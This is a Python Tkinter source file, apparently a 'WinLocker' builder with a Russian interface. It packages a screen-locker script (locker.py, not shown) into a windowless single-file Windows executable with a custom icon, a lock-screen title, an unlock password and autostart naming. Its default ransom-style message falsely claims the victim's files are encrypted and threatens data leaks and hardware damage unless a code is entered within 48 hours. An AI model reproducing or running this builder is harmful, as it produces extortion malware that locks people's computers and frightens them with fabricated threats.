import hashlib
import json
import os
import shutil
import subprocess
import sys
import threading
import tkinter as tk
from tkinter import filedialog, messagebox

HERE = os.path.dirname(os.path.abspath(__file__))
LOCKER = os.path.join(HERE, "locker.py")

BG = "#0F0F0F"
FG = "#7e7e7e"
ACCENT = "#c9c9c9"

def sha256(text: str) -> str:
    return hashlib.sha256(text.encode("utf-8")).hexdigest()

def safe_name(name: str) -> str:
    keep = "-_() "
    cleaned = "".join(c for c in name if c.isalnum() or c in keep).strip()
    return cleaned or "PCLocker"

class BuilderApp:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("Builder WinLocker by Skylone_")
        self.root.configure(bg=BG)
        self.root.geometry("600x850")
        self.app_name = tk.StringVar(value="WinLocker")
        self.title_text = tk.StringVar(value="Windows заблокирован")
        self.password = tk.StringVar(value="1337")
        self.attempt_delay = tk.StringVar(value="60")
        self._build_ui()

    def _label(self, parent, text):
        return tk.Label(parent, text=text, fg=FG, bg=BG, font=("Segoe UI", 11), anchor="w")

    def _entry(self, parent, var, show=None):
        return tk.Entry(parent, textvariable=var, show=show, font=("Segoe UI", 12),
                        bg="#141414", fg=FG, insertbackground=FG, relief="flat",
                        highlightthickness=1, highlightbackground="#3A3A3A",
                        highlightcolor=ACCENT)

    def _build_ui(self):
        pad = {"padx": 24, "pady": (6, 0)}
        tk.Label(self.root, text="Сборка .exe Винлокера",
                 fg=FG, bg=BG, font=("Segoe UI", 18, "bold")).pack(padx=24, pady=(20, 4), anchor="w")
        tk.Label(self.root, text="Заполни поля и нажми «Собрать EXE»",
                 fg="#b1b1b1", bg=BG, font=("Segoe UI", 10)).pack(padx=24, anchor="w")

        self._label(self.root, "Название (имя exe и подпись в автозапуске):").pack(fill="x", **pad)
        self._entry(self.root, self.app_name).pack(fill="x", padx=24, ipady=5)

        self._label(self.root, "Заголовок на экране блокировки :").pack(fill="x", **pad)
        self._entry(self.root, self.title_text).pack(fill="x", padx=24, ipady=5)

        self._label(self.root, "Пароль для разблокировки :").pack(fill="x", **pad)
        self._entry(self.root, self.password).pack(fill="x", padx=24, ipady=5)

        self._label(self.root, "Задержка после попытки (сек) :").pack(fill="x", **pad)
        self._entry(self.root, self.attempt_delay).pack(fill="x", padx=24, ipady=5)

        self._label(self.root, "Текст сообщения :").pack(fill="x", **pad)
        self.threat_text_widget = tk.Text(self.root, height=8, font=("Segoe UI", 11),
                                          bg="#141414", fg=FG, insertbackground=FG,
                                          relief="flat", highlightthickness=1,
                                          highlightbackground="#3A3A3A",
                                          highlightcolor=ACCENT, wrap="word")
        self.threat_text_widget.pack(fill="x", padx=24, pady=(0, 10))
        self.threat_text_widget.insert("1.0", "Упс! Вы подверглись хакерской атаке и теперь Ваш компьютер заблокирован, а все имеющиеся диски и файлы на них зашифрованы хакерской группировкой. Любые действия, связанные с попыткой наебать систему нанесут непоправимый вред Вашему компьютеру и приведут к потере всех важных файлов без возможности восстановления. При попытке снять блокировку все ваши данные будут выгружены в сеть и будет подана рекурсивная нагрузка на ваш процессор, что приведет к его неисправности. У вас есть 48 часов с момента запуска чтобы ввести код.")

        # Логотип (иконка exe)
        self._label(self.root, "Иконка для exe (необязательно):").pack(fill="x", **pad)
        row = tk.Frame(self.root, bg=BG)
        row.pack(fill="x", padx=24)
        self.logo_path = tk.StringVar()
        self._entry(row, self.logo_path).pack(side="left", fill="x", expand=True, ipady=5)
        tk.Button(row, text="Выбрать...", command=self._pick_logo,
                  bg="#141414", fg=FG, relief="flat", cursor="hand2",
                  padx=12).pack(side="left", padx=(8, 0))

        self.build_btn = tk.Button(self.root, text="Собрать EXE", command=self._build_clicked,
                                   bg=ACCENT, fg="white", activebackground="#2563eb",
                                   activeforeground="white", relief="flat", cursor="hand2",
                                   font=("Segoe UI", 13, "bold"), padx=20, pady=10)
        self.build_btn.pack(pady=(18, 6))

        self.status = tk.Label(self.root, text="", fg="#9ca3af", bg=BG,
                               font=("Segoe UI", 10), wraplength=550, justify="left")
        self.status.pack(padx=24, fill="x")

    def _pick_logo(self):
        path = filedialog.askopenfilename(
            title="Выбери иконку для exe",
            filetypes=[("Изображения", "*.png *.jpg *.jpeg *.ico *.gif *.bmp"),
                       ("Все файлы", "*.*")],
        )
        if path:
            self.logo_path.set(path)

    def _set_status(self, text, color="#9ca3af"):
        self.status.config(text=text, fg=color)
        self.root.update_idletasks()

    def _build_clicked(self):
        if not os.path.exists(LOCKER):
            messagebox.showerror("Ошибка", f"Не найден locker.py рядом с билдером:\n{LOCKER}")
            return
        if not self.password.get():
            messagebox.showerror("Ошибка", "Введите пароль.")
            return
        self.build_btn.config(state="disabled")
        threading.Thread(target=self._build, daemon=True).start()

    def _build(self):
        try:
            name = safe_name(self.app_name.get())
            logo_src = self.logo_path.get().strip()
            work = os.path.join(HERE, "_build")
            os.makedirs(work, exist_ok=True)

            shutil.copy2(LOCKER, os.path.join(work, "locker.py"))

            # Проверяем наличие img.png рядом с билдером
            img_src = os.path.join(HERE, "img.png")
            add_data = []
            sep = ";" if os.name == "nt" else ":"

            if os.path.exists(img_src):
                shutil.copy2(img_src, os.path.join(work, "img.png"))
                add_data.append(f"img.png{sep}.")

            icon_arg = []
            if logo_src and os.path.exists(logo_src):
                ico_path = self._make_icon(logo_src, work)
                if ico_path:
                    icon_arg = ["--icon", ico_path]

            try:
                delay_sec = max(0, int(float(self.attempt_delay.get() or 0)))
            except ValueError:
                delay_sec = 60

            threat_text = self.threat_text_widget.get("1.0", tk.END).strip()

            cfg = {
                "title": self.title_text.get() or "Windows заблокирован",
                "title_font_size": 24,
                "text_font_size": 14,
                "password_hash": sha256(self.password.get()),
                "attempt_delay_seconds": delay_sec,
                "threat_text": threat_text, # Текст передаем только отсюда
            }
            cfg_path = os.path.join(work, "lock_config.json")
            with open(cfg_path, "w", encoding="utf-8") as f:
                json.dump(cfg, f, ensure_ascii=False, indent=2)
            add_data.append(f"lock_config.json{sep}.")

            self._set_status("Устанавливаю PyInstaller и Pillow...")
            subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "pyinstaller"], check=True)
            has_pillow = subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "pillow"]).returncode == 0

            self._set_status("Собираю EXE, это может занять 1-2 минуты...")
            cmd = [sys.executable, "-m", "PyInstaller", "--onefile", "--noconsole",
                   "--name", name, "--distpath", os.path.join(HERE, "dist"),
                   "--workpath", os.path.join(work, "pyi"),
                   "--specpath", work]
            for d in add_data:
                cmd += ["--add-data", d]
            cmd += icon_arg
            cmd += [os.path.join(work, "locker.py")]

            subprocess.run(cmd, check=True, cwd=work)

            out = os.path.join(HERE, "dist", name + ".exe")
            if os.path.exists(out):
                self._set_status(f"Готово! Файл: {out}", "#34d399")
                messagebox.showinfo("Готово", f"EXE собран:\n{out}")
            else:
                self._set_status("Сборка завершилась, но exe не найден.", "#f87171")
        except subprocess.CalledProcessError as e:
            self._set_status(f"Ошибка сборки: {e}", "#f87171")
            messagebox.showerror("Ошибка", "Сборка не удалась.")
        except Exception as e:
            self._set_status(f"Ошибка: {e}", "#f87171")
        finally:
            self.build_btn.config(state="normal")

    def _make_icon(self, src, work):
        try:
            from PIL import Image
            img = Image.open(src).convert("RGBA")
            ico_path = os.path.join(work, "app.ico")
            img.save(ico_path, format="ICO", sizes=[(16, 16), (32, 32), (48, 48), (64, 64), (128, 128), (256, 256)])
            return ico_path
        except Exception:
            return None

    def run(self):
        self.root.mainloop()

if __name__ == "__main__":
    BuilderApp().run()